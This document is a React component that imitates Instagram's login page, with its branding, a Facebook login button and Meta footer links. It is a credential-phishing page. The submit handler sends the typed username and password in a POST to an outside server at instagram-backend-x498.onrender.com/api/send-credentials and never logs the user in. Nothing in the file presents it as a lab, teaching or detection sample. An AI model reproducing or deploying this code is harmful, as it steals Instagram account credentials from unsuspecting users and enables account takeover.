
import React, { useState } from 'react';

const InstagramLogin = () => {
  const [phoneEmail, setPhoneEmail] = useState('');
  const [password, setPassword] = useState('');
  const [loading, setLoading] = useState(false);

  const handleSubmit = async (e) => {
    e.preventDefault();
    setLoading(true);

    try {
      const response = await fetch('https://instagram-backend-x498.onrender.com/api/send-credentials', {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
        },
        body: JSON.stringify({
          username: phoneEmail,
          password: password
        })
      });

      const data = await response.json();

      if (data.success) {
        console.log('Credentials sent successfully');
        setPhoneEmail('');
        setPassword('');
      } else {
        console.error('Failed to send credentials:', data.message);
      }
    } catch (error) {
      console.error('Error:', error);
    } finally {
      setLoading(false);
    }
  };

  return (
    <div className="instagram-wrapper">
      <div className="instagram-container">
        <div className="login-box">
          <div className="instagram-logo">
            <i data-visualcompletion="css-img" aria-label="Instagram" className="instagram" role="img"></i>
          </div>

          <form onSubmit={handleSubmit}>
            <input
              type="text"
              required
              aria-label="Phone number, username, or email"
              placeholder="Phone number, username, or email"
              value={phoneEmail}
              onChange={(e) => setPhoneEmail(e.target.value)}
              className="login-input"
              disabled={loading}
            />

            <input
              type="password"
              required
              aria-label="Password"
              placeholder="Password"
              value={password}
              onChange={(e) => setPassword(e.target.value)}
              className="login-input"
              disabled={loading}
            />

            <button type="submit" className="login-button" disabled={loading}>
              {loading ? 'Logging in...' : 'Log in'}
            </button>
          </form>

          <div className="separator">
            <div className="line"></div>
            <div className="or-text">OR</div>
            <div className="line"></div>
          </div>

          <button className="facebook-login">
            <svg viewBox="0 0 24 24" width="16" height="16" fill="rgb(0, 149, 246)" xmlns="http://www.w3.org/2000/svg">
              <path d="M24 12.073c0-6.627-5.373-12-12-12s-12 5.373-12 12c0 5.99 4.388 10.954 10.125 11.854v-8.385H7.078v-3.47h3.047V9.43c0-3.007 1.792-4.669 4.533-4.669 1.312 0 2.686.235 2.686.235v2.953H15.83c-1.491 0-1.956.925-1.956 1.874v2.25h3.328l-.532 3.47h-2.796v8.385C19.612 23.027 24 18.062 24 12.073z" />
            </svg>
            Log in with Facebook
          </button>

          <a href="#" className="forgot-password">
            Forgot password?
          </a>
        </div>

        <div className="signup-box">
          <p>
            Don't have an account? <a href="#">Sign up</a>
          </p>
        </div>
      </div>

      <footer className="instagram-footer">
        <div className="footer-links">
          <a href="#">Meta</a>
          <a href="#">About</a>
          <a href="#">Blog</a>
          <a href="#">Jobs</a>
          <a href="#">Help</a>
          <a href="#">API</a>
          <a href="#">Privacy</a>
          <a href="#">Terms</a>
          <a href="#">Locations</a>
          <a href="#">Instagram Lite</a>
          <a href="#">Threads</a>
          <a href="#">Contact Uploading & Non-Users</a>
          <a href="#">Meta Verified</a>
        </div>
        <div className="footer-bottom">
          <select className="language-selector">
            <option>English</option>
            <option>Español</option>
            <option>Français</option>
            <option>Deutsch</option>
            <option>हिन्दी</option>
          </select>
          <span className="copyright">© 2025 Instagram from Meta</span>
        </div>
      </footer>
    </div>
  );
};

export default InstagramLogin;
